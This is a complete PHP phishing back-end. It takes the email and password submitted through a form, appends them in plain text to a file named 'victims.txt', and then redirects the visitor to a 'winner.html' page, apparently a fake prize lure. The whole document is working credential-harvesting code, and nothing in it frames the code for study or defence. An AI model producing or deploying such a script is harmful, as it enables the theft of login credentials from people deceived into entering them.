<?php
$email = $_POST['email'];
$password = $_POST['password'];

// Save to victims.txt
$file = fopen("victims.txt", "a");
fwrite($file, "Email: $email | Password: $password\n");
fclose($file);

// After saving, redirect to "winner" page
header("Location: winner.html");
exit();
?>